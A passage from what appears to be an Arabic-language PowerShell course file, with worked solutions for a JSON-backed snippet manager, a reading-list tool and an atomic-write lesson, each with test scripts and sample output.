    if (-not $PSCmdlet.ShouldProcess("#$($item.id) $Text", 'add')) { return }
    $data.items = @($data.items) + $item
    $data.nextId = [int]$data.nextId + 1
    Write-Store -Data $data
    ConvertTo-Snip $item
}

function Find-Snip {
    $items = @((Read-Store).items)
    if ($Text) {
        $w = $Text.ToLower()
        $items = @($items | Where-Object { $_.text -like "*$Text*" -or @($_.tags) -contains $w })
    }
    if ($Tag) { $items = @($items | Where-Object { @($_.tags) -contains $Tag.ToLower() }) }
    $items | Sort-Object { [int]$_.id } | ForEach-Object { ConvertTo-Snip $_ }
}

function Remove-Snip {
    if (-not $script:IdSet) { throw 'محتاج رقم: .\snip.ps1 rm -Id 3' }
    $data = Read-Store
    $hit = @($data.items | Where-Object { [int]$_.id -eq $Id })
    if ($hit.Count -eq 0) { throw "مفيش snippet رقمه $Id" }
    if (-not $PSCmdlet.ShouldProcess("#$Id $($hit[0].text)", 'remove')) { return }
    $data.items = @($data.items | Where-Object { [int]$_.id -ne $Id })
    Write-Store -Data $data
    ConvertTo-Snip $hit[0]
}

function Export-Snip {
    if (-not $Path) { throw 'محتاج مسار الملف: .\snip.ps1 export -Path snips.csv' }
    $rows = @((Read-Store).items) | ForEach-Object {
        [pscustomobject]@{ id = $_.id; text = $_.text; tags = (@($_.tags) -join ";"); created = (ConvertTo-Snip $_).created }
    }
    if (-not $PSCmdlet.ShouldProcess($Path, "export $(@($rows).Count) snippets")) { return }
    $csv = @{ Path = $Path; Encoding = 'UTF8' }
    if ($PSVersionTable.PSVersion.Major -lt 6) { $csv.NoTypeInformation = $true }
    $rows | Export-Csv @csv -WhatIf:$false -Confirm:$false
    Get-Item -LiteralPath $Path
}

function Import-Snip {
    if (-not $Path) { throw 'محتاج مسار الملف: .\snip.ps1 import -Path snips.csv' }
    if (-not (Test-Path -LiteralPath $Path)) { throw "مفيش ملف بالاسم ده: $Path" }
    $rows = @(Import-Csv -LiteralPath $Path -Encoding UTF8)
    $line = 1
    foreach ($r in $rows) {
        $line++
        if ($null -eq $r.PSObject.Properties['text']) { throw "الملف مفيهوش عمود text: $Path" }
        if ([string]::IsNullOrWhiteSpace($r.text)) { throw "سطر $line في $Path من غير text (ومفيش حاجة اتضافت)" }
    }
    $data = Read-Store
    if (-not $PSCmdlet.ShouldProcess($Path, "import $($rows.Count) snippets")) { return }
    $new = foreach ($r in $rows) {
        $tg = if ($r.PSObject.Properties['tags']) { $r.tags -split ';' } else { @() }
        New-SnipItem -NewId $data.nextId -T $r.text -Tg $tg
        $data.nextId = [int]$data.nextId + 1
    }
    $data.items = @($data.items) + @($new)
    Write-Store -Data $data
    $new | ForEach-Object { ConvertTo-Snip $_ }
}

$script:IdSet = $PSBoundParameters.ContainsKey('Id')
switch ($Action) {
    'add'    { Add-Snip }
    'find'   { Find-Snip }
    'rm'     { Remove-Snip }
    'export' { Export-Snip }
    'import' { Import-Snip }
}
~~~

**قرارات التصميم:**

| الحتة | ليه |
|---|---|
| الملف [[{ nextId, items }]] | الـ id عمره ما بيرجع بعد [[rm]] (تمرين الـ id) |
| [[Read-Store]] بيرمي لو مفيش [[nextId]] | ملف بايظ أو مش بتاعنا = «تالف» بدل ما نكتب فوقه |
| [[Save-Backup]] قبل كل نقل، وتقليم لـ [[$Keep]] | مشروع النسخ الاحتياطية |
| [[ConvertTo-Snip]] | كل الناتج objects من نوع [[Snip]] بنفس الأعمدة، و [[ToString]] بيرجّع النص |
| [[ShouldProcess]] في [[add]] و [[rm]] و [[export]] و [[import]] | [[-WhatIf]] و [[-Confirm]] على كل تغيير |
| [[import]] بيفحص كل السطور **قبل** ما يكتب | «الكل أو ولا حاجة» زي تمرين [[rm]] بأكتر من رقم |
| [[$script:IdSet]] محسوب في مستوى السكربت | [[$PSBoundParameters]] جوه [[Remove-Snip]] هيبقى فاضي (فخ النطاق) |
| [[-NoTypeInformation]] في 5.1 بس | في 7.7 بقى obsolete وبيطلّع WARNING، وفي 5.1 من غيره أول سطر [[#TYPE]] |

**فخ وقعنا فيه وإحنا بنكتبه:** أول نسخة كان فيها [[tags = @($Tg | ForEach-Object { $_.Trim().ToLower() } | ...)]]. أول [[add]] من غير [[-Tags]] وقع:

~~~text الناتج (PowerShell 7.7 و 5.1، أول نسخة)
FAIL  الـ id مبيتكررش بعد rm (رمى: You cannot call a method on a null-valued expression.)
~~~

السبب إن [[$null | ForEach-Object { }]] **بيشغّل الكتلة مرة** و [[$_]] بـ [[$null]]، فـ [[$null.Trim()]] وقعت. الحل اللي في الكود: [[@($Tg) | Where-Object { $_ } | ForEach-Object { ... }]]، فالـ [[$null]] بيتشال قبل ما يوصل.

**وفخ تاني:** في 7 [[created]] بيرجع من الـ JSON [[datetime]]، فـ [[Export-Csv]] كان بيكتبه [[12/23/2026 9:17:50 PM]]. عشان كده [[ConvertTo-Snip]] بيحوّله نص بصيغة [[o]] لو لقاه تاريخ.

**الاختبارات:**

~~~powershell test.ps1
param([string]$Tool = "$PSScriptRoot\snip.ps1")
$ErrorActionPreference = 'Stop'
$script:pass = 0; $script:fail = 0
$dir = Join-Path $env:TEMP ("snip-test-" + [guid]::NewGuid().ToString('N').Substring(0, 8))
New-Item -ItemType Directory $dir | Out-Null
$store = Join-Path $dir 'snips.json'

function Check([string]$Name, [scriptblock]$Test) {
    try { $ok = & $Test } catch { $ok = $false; $Name += " (رمى: $($_.Exception.Message))" }
    if ($ok) { $script:pass++; "ok    $Name" } else { $script:fail++; "FAIL  $Name" }
}
function Should-Throw([scriptblock]$Code, [string]$Like) {
    try { & $Code *> $null } catch { return ($_.Exception.Message -like "*$Like*") }
    return $false
}
function S { & $Tool @args -StorePath $store }

Check 'add بيرجّع object برقم 1' { (S add 'docker ps -a' -Tags docker, list).id -eq 1 }
Check 'add تاني وتالت' { (S add 'git log --oneline' -Tags git).id -eq 2 -and (S add 'docker image prune' -Tags Docker).id -eq 3 }
Check 'find بكلمة' { @(S find 'log').Count -eq 1 }
Check 'find بتاج (والتاج اتحفظ lower)' { @(S find -Tag docker).Count -eq 2 }
Check 'tags متخزّنة array' { @((S find -Tag git)[0].tags).Count -eq 1 }
Check 'ToString بيرجّع النص' { "$((S find 'oneline'))" -eq 'git log --oneline' }
Check 'add من غير نص بيرمي' { Should-Throw { S add } 'محتاج نص' }
Check 'rm -WhatIf مبيمسحش' { S rm -Id 2 -WhatIf *> $null; @(S find).Count -eq 3 }
Check 'rm بيمسح' { (S rm -Id 2).id -eq 2 -and @(S find).Count -eq 2 }
Check 'rm لرقم مش موجود بيرمي' { Should-Throw { S rm -Id 99 } 'مفيش snippet رقمه 99' }
Check 'الـ id مبيتكررش بعد rm' { S rm -Id 3 | Out-Null; (S add 'whoami').id -eq 4 }
$csv = Join-Path $dir 'out.csv'
Check 'export بيكتب CSV' { S export -Path $csv | Out-Null; @(Import-Csv $csv -Encoding UTF8).Count -eq 2 }
Check 'import بيضيف بأرقام جديدة' { $n = @(S import -Path $csv); $n.Count -eq 2 -and $n[0].id -eq 5 -and @(S find).Count -eq 4 }
$bad = Join-Path $dir 'bad.csv'
"text,tags$__btn""ls -la"",linux$__btn,linux$__btn""pwd"",linux" | Set-Content $bad -Encoding utf8
Check 'import لملف فيه سطر بايظ بيرفض الكل' { (Should-Throw { S import -Path $bad } 'سطر 3') -and @(S find).Count -eq 4 }
Check 'import -WhatIf مبيضيفش' { S import -Path $csv -WhatIf *> $null; @(S find).Count -eq 4 }
Check 'النسخ الاحتياطية مبتزيدش عن 7' { 1..6 | ForEach-Object { S add "echo $_" | Out-Null }; @(Get-ChildItem (Join-Path $dir 'backups')).Count -eq 7 }
Check 'كل نسخة JSON سليم' { @(Get-ChildItem (Join-Path $dir 'backups') | Where-Object { -not ((Get-Content $_.FullName -Raw -Encoding utf8 | ConvertFrom-Json).nextId) }).Count -eq 0 }
Check 'store تالف بيرمي رسالة فيها تالف' { '{ broken' | Set-Content $store; Should-Throw { S find } 'تالف' }

Remove-Item $dir -Recurse -Force
"$script:pass نجحوا، $script:fail فشلوا"
if ($script:fail -gt 0) { exit 1 } else { exit 0 }
~~~

كل اختبار [[Check 'الاسم' { شرط }]] بيرجّع [[True]] أو [[False]]، و [[S]] اختصار بينادي الأداة على store مؤقت جوه فولدر باسم عشوائي في [[TEMP]] بيتمسح في الآخر. مفيش ternary عشان يشتغل في 5.1.

~~~powershell
pwsh -NoProfile -File .\test.ps1; "exit: $LASTEXITCODE"
powershell -NoProfile -File .\test.ps1; "exit: $LASTEXITCODE"
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج، غير اسم الفولدر المؤقت)
ok    add بيرجّع object برقم 1
ok    add تاني وتالت
ok    find بكلمة
ok    find بتاج (والتاج اتحفظ lower)
ok    tags متخزّنة array
ok    ToString بيرجّع النص
ok    add من غير نص بيرمي
What if: Performing the operation "remove" on target "#2 git log --oneline".
ok    rm -WhatIf مبيمسحش
ok    rm بيمسح
ok    rm لرقم مش موجود بيرمي
ok    الـ id مبيتكررش بعد rm
ok    export بيكتب CSV
ok    import بيضيف بأرقام جديدة
ok    import لملف فيه سطر بايظ بيرفض الكل
What if: Performing the operation "import 2 snippets" on target "C:\Users\student\lab\tmp\snip-test-10cdabc8\out.csv".
ok    import -WhatIf مبيضيفش
ok    النسخ الاحتياطية مبتزيدش عن 7
ok    كل نسخة JSON سليم
ok    store تالف بيرمي رسالة فيها تالف
18 نجحوا، 0 فشلوا
exit: 0
~~~

**[[import]] لملف فيه سطر بايظ:** الملف التجريبي فيه [[ls -la]] وبعده سطر [[text]] بتاعه فاضي وبعده [[pwd]]. الأداة رفضت برسالة فيها [[سطر 3]] (سطر العناوين رقم ١)، والعدد فضل ٤، يعني حتى [[ls -la]] اللي قبله متضافش.

**استخدام عادي:**

~~~powershell
.\snip.ps1 add 'docker ps -a' -Tags docker, list | Format-Table id, text, tags
.\snip.ps1 add 'docker logs -f web' -Tags docker | Out-Null
.\snip.ps1 add 'git switch -c fix-login' -Tags git | Out-Null
.\snip.ps1 find docker | Format-Table id, text, tags
.\snip.ps1 find | Where-Object { $_.tags -contains 'git' } | Select-Object -ExpandProperty text
try { .\snip.ps1 rm -Id 9 } catch { $_.Exception.Message }
try { .\snip.ps1 import -Path .\nope.csv } catch { $_.Exception.Message }
try { .\snip.ps1 export } catch { $_.Exception.Message }
.\snip.ps1 rm -Id 1 -WhatIf
.\snip.ps1 export -Path .\snips.csv | Select-Object -ExpandProperty Name
Get-Content .\snips.csv -Encoding utf8
~~~

~~~text الناتج (PowerShell 7.7، من غير السطور الفاضية)
id text         tags
-- ----         ----
 1 docker ps -a {docker, list}
id text               tags
-- ----               ----
 1 docker ps -a       {docker, list}
 2 docker logs -f web {docker}
git switch -c fix-login
مفيش snippet رقمه 9
مفيش ملف بالاسم ده: .\nope.csv
محتاج مسار الملف: .\snip.ps1 export -Path snips.csv
What if: Performing the operation "remove" on target "#1 docker ps -a".
snips.csv
"id","text","tags","created"
"1","docker ps -a","docker;list","<created>"
"2","docker logs -f web","docker","<created>"
"3","git switch -c fix-login","git","<created>"
~~~

(عمود [[created]] فيه وقت الإضافة بصيغة ISO زي [[2026-12-23T21:21:28.0904497+02:00]]؛ السكربت اللي جرّبنا بيه استبدله بـ [[<created>]] في العرض.) وفي 5.1 نفس السطور.

**[[find docker | Set-Clipboard]]:** ما جرّبناش الـ clipboard الحقيقي في المعمل. اللي جرّبناه إن الـ object بيتحوّل للنص بتاعه لما يدخل parameter نوعه [[string[]]]، وده نوع [[-Value]] في [[Set-Clipboard]] حسب توثيق Microsoft:

~~~powershell
function Show-AsStrings { param([Parameter(ValueFromPipeline)][string[]]$Value) process { "-> $Value" } }
.\snip.ps1 find 'logs' | Show-AsStrings
~~~

~~~text الناتج (PowerShell 7.7 و 5.1)
-> docker logs -f web
~~~

وده بسبب [[ToString]] اللي [[ConvertTo-Snip]] ضافها. ولو عايز الشكل اللي مفيهوش أي اعتماد على [[ToString]]، اكتبها صريحة: [[.\snip.ps1 find docker | ForEach-Object text | Set-Clipboard]].` },
        { lvl: 'فكرة', t: R`أداة بيانات لحاجة في حياتك`, what: R`اختار حاجة بتتابعها في ورقة أو في دماغك (كتب بتقراها، تمرين، مذاكرة، فلوس سلّفتها، أفلام...) وابنيلها أداة بأوامر فرعية بتخزّن في JSON، بنفس قواعد المشروع: كتابة آمنة، و objects مش نصوص، ورسايل خطأ فيها المدخل، واختبارات. انت اللي بتصمم الحقول والأوامر.`, done: R`الأداة فيها ٣ أوامر على الأقل، وبتتقري تاني بعد ما تقفل النافذة، وناتجها بيتفلتر بـ [[Where-Object]] ويتصدّر بـ [[Export-Csv]] من غير ما تكتب كود زيادة، و [[test.ps1]] بيعدّي.`, ext: R`زوّد أمر [[stats]] بتقرير أسبوعي، وحوّلها لموديول (مشروع ٣)، واعرض الأرقام في صفحة HTML بـ [[ConvertTo-Html]].`, sol: R`**مثال محلول: قايمة الكتب اللي بتقراها.** الحقول: [[id]] و [[title]] و [[pages]] و [[at]] (وصلت لصفحة كام) و [[finished]] (تاريخ ما خلصته). والأوامر: [[add]] و [[list]] و [[page]] و [[finish]].

~~~powershell books.ps1
[CmdletBinding(SupportsShouldProcess)]
param(
    [Parameter(Position = 0)][ValidateSet('add', 'list', 'page', 'finish')][string]$Action = 'list',
    [Parameter(Position = 1)][string]$Title,
    [int]$Pages,
    [int]$Id,
    [int]$At,
    [string]$StorePath = "$env:LOCALAPPDATA\books\books.json"
)
$ErrorActionPreference = 'Stop'

function Read-Store {
    if (-not (Test-Path -LiteralPath $StorePath)) { return @() }
    try {
        $raw = Get-Content -LiteralPath $StorePath -Raw -Encoding utf8
        if ([string]::IsNullOrWhiteSpace($raw)) { return @() }
        return @(($raw | ConvertFrom-Json))
    } catch { throw "ملف الكتب تالف: $StorePath" }
}
function Write-Store {
    param([array]$Items)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    ConvertTo-Json -InputObject @($Items) -Depth 5 | Set-Content -LiteralPath "$StorePath.tmp" -Encoding utf8 -WhatIf:$false -Confirm:$false
    Move-Item -LiteralPath "$StorePath.tmp" -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}
function Get-Book {
    param([array]$Items)
    $hit = @($Items | Where-Object { [int]$_.id -eq $Id })
    if ($hit.Count -eq 0) { throw "مفيش كتاب رقمه $Id" }
    $hit[0]
}

$books = @(Read-Store)
switch ($Action) {
    'add' {
        if ([string]::IsNullOrWhiteSpace($Title)) { throw 'محتاج اسم الكتاب: .\books.ps1 add "اسم الكتاب" -Pages 300' }
        if ($Pages -le 0) { throw "عدد الصفحات لازم يبقى أكبر من صفر (كتبت $Pages)" }
        $next = 1; if ($books.Count) { $next = [int]($books | Measure-Object id -Maximum).Maximum + 1 }
        $b = [pscustomobject]@{ id = $next; title = $Title; pages = $Pages; at = 0; finished = $null }
        if ($PSCmdlet.ShouldProcess("#$next $Title", 'add')) { Write-Store (@($books) + $b); $b }
    }
    'list' {
        $books | ForEach-Object {
            $_ | Add-Member -NotePropertyName percent -NotePropertyValue ([math]::Floor(100 * $_.at / $_.pages)) -PassThru
        }
    }
    'page' {
        $b = Get-Book $books
        if ($At -lt 0 -or $At -gt $b.pages) { throw "الصفحة $At برا الكتاب (1 لـ $($b.pages))" }
        if ($PSCmdlet.ShouldProcess("#$Id $($b.title)", "page $At")) { $b.at = $At; Write-Store $books; $b }
    }
    'finish' {
        $b = Get-Book $books
        if ($b.finished) { Write-Warning "#$Id خلصته قبل كده ($($b.finished))"; return }
        if ($PSCmdlet.ShouldProcess("#$Id $($b.title)", 'finish')) {
            $b.at = $b.pages; $b.finished = (Get-Date).ToString('yyyy-MM-dd'); Write-Store $books; $b
        }
    }
}
~~~

**قواعد المشروع في الكود:** كتابة آمنة ([[.tmp]] ثم [[Move-Item]]) بتصليحات 5.1، وكل أمر بيرجّع object، و [[list]] بيضيف عمود محسوب [[percent]]، والرسايل فيها المدخل الغلط ([[الصفحة 999 برا الكتاب (1 لـ 320)]])، و [[finish]] مرتين تحذير مش خطأ، و [[-WhatIf]] على كل تغيير.

~~~powershell books-test.ps1
$ErrorActionPreference = 'Stop'
$script:pass = 0; $script:fail = 0
$store = Join-Path $env:TEMP ("books-test-{0}.json" -f [guid]::NewGuid().ToString('N').Substring(0, 8))
function B { & "$PSScriptRoot\books.ps1" @args -StorePath $store }
function Check([string]$Name, [scriptblock]$Test) {
    try { $ok = & $Test } catch { $ok = $false; $Name += " (رمى: $($_.Exception.Message))" }
    if ($ok) { $script:pass++; "ok    $Name" } else { $script:fail++; "FAIL  $Name" }
}
function Should-Throw([scriptblock]$Code, [string]$Like) {
    try { & $Code *> $null } catch { return ($_.Exception.Message -like "*$Like*") }
    return $false
}
Check 'add أول كتاب' { (B add 'كتاب أ' -Pages 200).id -eq 1 }
Check 'add تاني على ملف فيه واحد' { (B add 'كتاب ب' -Pages 120).id -eq 2 }
Check 'page بتحدّث والنسبة صح' { B page -Id 1 -At 50 | Out-Null; (B list | Where-Object id -eq 1).percent -eq 25 }
Check 'صفحة برا الكتاب بترمي' { Should-Throw { B page -Id 1 -At 999 } 'برا الكتاب' }
Check 'finish بيقفل الكتاب' { (B finish -Id 2).finished -ne $null }
Check 'كتاب مش موجود' { Should-Throw { B finish -Id 9 } 'رقمه 9' }
Check 'pages سالبة' { Should-Throw { B add 'x' -Pages -3 } 'أكبر من صفر' }
Remove-Item $store
"$script:pass نجحوا، $script:fail فشلوا"
if ($script:fail -gt 0) { exit 1 } else { exit 0 }
~~~

~~~powershell
.\books.ps1 add 'العادات الذرية' -Pages 320 | Out-Null
.\books.ps1 add 'فن اللامبالاة' -Pages 270 | Out-Null
.\books.ps1 add 'كود نظيف' -Pages 430 | Out-Null
.\books.ps1 page -Id 1 -At 160 | Out-Null
.\books.ps1 finish -Id 2 | Out-Null
pwsh -NoProfile -Command ".\books.ps1 list | Format-Table"     # نافذة جديدة
.\books.ps1 list | Where-Object { -not $_.finished -and $_.percent -lt 50 } | Select-Object -ExpandProperty title
.\books.ps1 list | Export-Csv .\books.csv -Encoding UTF8       # في 5.1 زوّد -NoTypeInformation
Get-Content .\books.csv -Encoding utf8
.\books.ps1 finish -Id 2
.\books-test.ps1; "exit: $LASTEXITCODE"
~~~

~~~text الناتج (PowerShell 7.7)
id title          pages  at finished   percent
-- -----          -----  -- --------   -------
 1 العادات الذرية   320 160              50.00
 2 فن اللامبالاة    270 270 2026-12-23  100.00
 3 كود نظيف         430   0               0.00
كود نظيف
"id","title","pages","at","finished","percent"
"1","العادات الذرية","320","160",,"50"
"2","فن اللامبالاة","270","270","2026-12-23","100"
"3","كود نظيف","430","0",,"0"
WARNING: #2 خلصته قبل كده (2026-12-23)
ok    add أول كتاب
ok    add تاني على ملف فيه واحد
ok    page بتحدّث والنسبة صح
ok    صفحة برا الكتاب بترمي
ok    finish بيقفل الكتاب
ok    كتاب مش موجود
ok    pages سالبة
7 نجحوا، 0 فشلوا
exit: 0
~~~

في 5.1 نفس الناتج، والفرق الوحيد إن [[percent]] بيتعرض [[50]] بدل [[50.00]].

**التلات شروط اتحققت:** الأداة اتقرت من نافذة جديدة، و [[Where-Object]] و [[Export-Csv]] اشتغلوا على الناتج من غير سطر زيادة في الأداة، والاختبارات عدّت.

**فخ لقيناه في 5.1 بس:** أول نسخة كان فيها [[$books = Read-Store]] من غير [[@( )]]:

~~~text الناتج (PowerShell 5.1، النسخة الأولى)
1
Count على object واحد = []
ok    add أول كتاب
FAIL  add تاني على ملف فيه واحد
ok    page بتحدّث والنسبة صح
ok    صفحة برا الكتاب بترمي
FAIL  finish بيقفل الكتاب (رمى: مفيش كتاب رقمه 2)
ok    كتاب مش موجود
ok    pages سالبة
5 نجحوا، 2 فشلوا
exit: 1
~~~

تاني كتاب خد رقم **1** تاني. السبب: لما الملف فيه كتاب واحد، [[return]] بيفرد القايمة فـ [[$books]] بيبقى object واحد، و **في 5.1 الـ [[pscustomobject]] الواحد ملوش [[.Count]]** (السطر التاني: فاضي)، فالشرط [[if ($books.Count)]] طلع [[False]] والرقم فضل ١. في 7 نفس النسخة عدّت السبعة لأن 7 بيدّي [[.Count]] = ١ لأي object. التصليح [[$books = @(Read-Store)]]، وده نفس درس [[@( )]] عند الاستخدام.

**لأداتك انت:** اختار الحاجة، واكتب الحقول في جدول قبل الكود (اسم، نوع، إجباري ولا لأ)، وبعدين الأوامر، وابدأ بـ [[Read-Store]] و [[Write-Store]] من المثال ده زي ما هما، وأول اختبارين: «add على ملف مش موجود» و «add تاني على ملف فيه عنصر واحد»، لأن دول اللي بيكشفوا فخاخ الوحدة دي.` },
      ],
      n: R`أداة [[task.ps1]] لمهامك من الترمنال: [[add]] و [[list]] و [[done]] و [[rm]] و [[stats]]، وبتخزّن في JSON. ٦ خطوات، وفيها فخّين حقيقيين وقعنا فيهم واتصلحوا قدامك، وفي الآخر اختبارات بتتشغّل`,
      items: [
        {
          cmd: "مشروع ٢ — التصميم والتخزين",
          pre: ["ps/مشروع ١ — ناديه من أي مكان", "ps/ConvertFrom-Json", "ps/Export-Csv / ConvertTo-Json", "ps/Move-Item / Rename-Item", "ps/try / catch"],
          ref: [
            { t: "Microsoft Learn: ConvertTo-Json", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/convertto-json" },
            { t: "Microsoft Learn: ConvertFrom-Json", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/convertfrom-json" },
            { t: "Microsoft Learn: Move-Item", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/move-item" },
            { t: "Microsoft Learn: Set-Content", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/set-content" },
            { t: "Microsoft Learn: about_Character_Encoding", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_character_encoding" },
          ],
          title: "أوامر فرعية، وكتابة ملف مش بتبوّظه لو وقعت في النص",
          learn: R`تخزّن بيانات في JSON، وتكتب الملف بطريقة متتلفش لو حصل قطع.`,
          out: R`ملف [[tasks.json]] بيتكتب ويتقرا بأمان.`,
          use: {
            prog: R`الكتابة الذرّية: اكتب في [[.tmp]] وبعدين [[Move-Item]]. نفس الحيلة في أي برنامج بيحفظ ملفات.`,
            cs: R`الـ atomicity: العملية تتم كلها أو متتمش. ده نفس ضمان الـ transaction في قاعدة البيانات، بس على مستوى الملف.`,
          },
          desc: R`الأداة دي فيها حاجة جديدة عن المشروع اللي فات: **بيانات بتفضل**. فأول قرارين: الأوامر الفرعية، وإزاي نكتب الملف من غير ما نخسر البيانات.

**الواجهة:**
[[.\task.ps1 add "اكتب التقرير" -Tag work -Due 2026-11-05]]
[[.\task.ps1 list -Tag work -Open]]
[[.\task.ps1 done -Id 3]]
[[.\task.ps1 rm -Id 3]]
[[.\task.ps1 stats]]

**القراية:** [[Read-Store]] بترجّع قايمة فاضية لو الملف مش موجود (أول تشغيل مش خطأ)، وبترمي رسالة واضحة لو الملف تالف.

**الكتابة الآمنة:** مينفعش تكتب فوق الملف على طول. لو الجهاز وقع في النص، تبقى خسرت كل حاجة. الطريقة الصح: اكتب في ملف مؤقت، وبعد ما يخلص بنجاح، **انقله** فوق الأصلي. النقل على نفس القرص عملية شبه لحظية.

[[, $Tasks | ConvertTo-Json]] — الفاصلة في الأول مش غلطة مطبعية: من غيرها، لو القايمة فيها عنصر واحد، [[ConvertTo-Json]] بيكتبه object مش array، ولما تقراه تاني يبقى شكله مختلف. الفاصلة بتلفّه في array ضمانًا.

و [[-Depth 5]] لأن الافتراضي ٢ مستويات بس، وأي حاجة أعمق بتتحوّل لنص.

**و [[-StorePath]] كـ parameter مش ثابت:** ده مش تفصيلة، ده اللي هيخليك تقدر تكتب اختبارات في الخطوة الأخيرة من غير ما تلمس بياناتك الحقيقية.`,
          example: R`function Read-Store {
    if (-not (Test-Path $StorePath)) { return @() }
    try {
        $raw = Get-Content $StorePath -Raw -Encoding utf8
        if ([string]::IsNullOrWhiteSpace($raw)) { return @() }
        return @($raw | ConvertFrom-Json)
    } catch {
        throw "ملف المهام تالف: $StorePath"
    }
}

function Write-Store {
    param([array]$Tasks)
    $dir = Split-Path -Parent $StorePath
    if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force -WhatIf:$false -Confirm:$false | Out-Null }
    $tmp = "$StorePath.tmp"
    , $Tasks | ConvertTo-Json -Depth 5 | Set-Content -Path $tmp -Encoding utf8 -WhatIf:$false -Confirm:$false
    Move-Item -Path $tmp -Destination $StorePath -Force -WhatIf:$false -Confirm:$false
}`,
          flag: "script",
          try: R`جرّب [[ConvertTo-Json]] على قايمة فيها عنصر واحد مرة بفاصلة في الأول ومرة من غيرها، وقارن الناتج: [[@(1) | ConvertTo-Json]] و [[, @(1) | ConvertTo-Json]].`,
          practice: [
            { lvl: 'سريع', t: R`في 7: [[@() | ConvertTo-Json]] و [[, @() | ConvertTo-Json]]، وبعدين التانية دي في [[powershell -NoProfile]].`, done: R`في 7 الأولى مبتطبعش ولا حرف، والتانية بتطبع قوسين مربعين فاضيين (array فاضي). في 5.1 التانية بتطبع object فيه [[value]] و [[Count]] بدل array، و [[ConvertTo-Json -InputObject @()]] بيطبع array فاضي في الاتنين.`, sol: R`~~~powershell
@() | ConvertTo-Json
, @() | ConvertTo-Json
ConvertTo-Json -InputObject @()
, @(1, 2) | ConvertTo-Json -Compress
ConvertTo-Json -InputObject @(1, 2) -Compress
~~~

~~~text الناتج (PowerShell 7.7)
[]
[]
[1,2]
[1,2]
~~~

السطر الأول **مطبعش ولا حرف**، فأول [[[]]] في الناتج ده بتاع السطر التاني.

~~~text الناتج (PowerShell 5.1)
{
    "value":  [

              ],
    "Count":  0
}
[

]
{"value":[1,2],"Count":2}
[1,2]
~~~

**ليه الأول فاضي؟** الـ pipeline بيفرد القايمة، والقايمة الفاضية ملهاش عناصر، فـ [[ConvertTo-Json]] مستلمش أي حاجة ومكتبش حاجة. ولو ده اتكتب في ملف المهام هيبقى ملف فاضي.

**ليه الفاصلة بتفرق في 5.1؟** الفاصلة بتعمل قايمة جواها قايمتك، والـ pipeline بيفك الغلاف البرّاني بس، فـ [[ConvertTo-Json]] بيستلم القايمة كحاجة واحدة. 7 بيكتبها array عادي، لكن 5.1 بيشوفها object ليه خاصيتين ([[value]] اللي فيها العناصر و [[Count]]) فبيكتبهم هما.

**[[-InputObject]]** بيدّي القايمة لـ [[ConvertTo-Json]] مباشرة من غير pipeline خالص، فمفيش فرد ومفيش غلاف، والناتج array في النسختين. عشان كده هو الشكل اللي بيشتغل في الاتنين.` },
            { lvl: 'تطبيق', t: R`مثّل وقعة في النص: اعمل بإيدك [[tasks.json.tmp]] فيه JSON ناقص (من غير القوس الأخير) جنب [[tasks.json]] سليم، وشغّل [[.\task.ps1 list]]. وبعدين بوّظ [[tasks.json]] نفسه.`, done: R`في الأولى [[list]] بيطلّع كل المهام زي ما هي ومش بيبص على الـ [[.tmp]] خالص. في التانية بيقف برسالة [[ملف المهام تالف]] ومعاها المسار، مش error أحمر من [[ConvertFrom-Json]].`, sol: R`~~~powershell
.\task.ps1 add 'اكتب التقرير' -Tag work | Out-Null
.\task.ps1 add 'اشتري لبن' -Tag home | Out-Null
$store = "$env:LOCALAPPDATA\task-tool\tasks.json"

# وقعة في النص: ملف مؤقت ناقص جنب الأصلي السليم
'[{"id": 1, "text": "نص' | Set-Content "$store.tmp" -Encoding utf8
.\task.ps1 list | Format-Table id, text, tag, done -AutoSize
Get-ChildItem (Split-Path $store) | Select-Object -ExpandProperty Name

# الأصلي نفسه بايظ
'[{"id": 1, "text": ' | Set-Content $store -Encoding utf8
.\task.ps1 list
~~~

~~~text الناتج (PowerShell 7.7)
id text         tag   done
-- ----         ---   ----
 1 اكتب التقرير work False
 2 اشتري لبن    home False

tasks.json
tasks.json.tmp
Exception: C:\Users\student\lab\task.ps1:27
Line |
  27 |          throw "ملف المهام تالف: $StorePath"
     |          ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
     | ملف المهام تالف:
     | C:\Users\student\lab\AppData\Local\task-tool\tasks.json
~~~

و [[$LASTEXITCODE]] بعد التانية طلع [[1]] (شغّلناها في عملية [[pwsh]] لوحدها عشان نقرا الكود).

**الأولى:** [[Read-Store]] بيقرا [[$StorePath]] بس، والـ [[.tmp]] اسمه مختلف فمحدش بيبص عليه. ده بالظبط معنى الكتابة الذرية: لو الجهاز وقع وهو بيكتب المؤقت، الأصلي لسه زي ما هو، وأقصى خسارة آخر تعديل. والـ [[.tmp]] الناقص بيتكتب فوقه في أول [[add]] جاية، لأن [[Set-Content]] بيكتب الملف من الأول.

**التانية:** [[ConvertFrom-Json]] رمى error جوه [[try]]، فالـ [[catch]] مسكه ورمى رسالتنا اللي فيها المسار. لو كنا سبنا الـ error الأصلي، اليوزر كان هيشوف رسالة تحويل JSON ومش هيعرف أنهي ملف ولا يعمل إيه.

**في 5.1:** نفس الكلام ونفس الرسالة بالشكل القديم ([[At ...task.ps1:27 char:9]] وتحتها [[CategoryInfo]])، بس ده بعد ما تصلّح الأداة لـ 5.1 (التمرين الجاي). بالكود زي ما هو في الدرس، تاني [[add]] في 5.1 بيقع قبل ما توصل للتجربة دي أصلًا:

~~~text الناتج (PowerShell 5.1، كود الدرس زي ما هو)
Measure-Object : The property "id" cannot be found in the input for any objects.
At C:\Users\student\lab\task.ps1:43 char:28
+ ...   return ([int]($Tasks | Measure-Object -Property id -Maximum).Maximu ...
+                              ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : InvalidArgument: (:) [Measure-Object], PSArgumentException
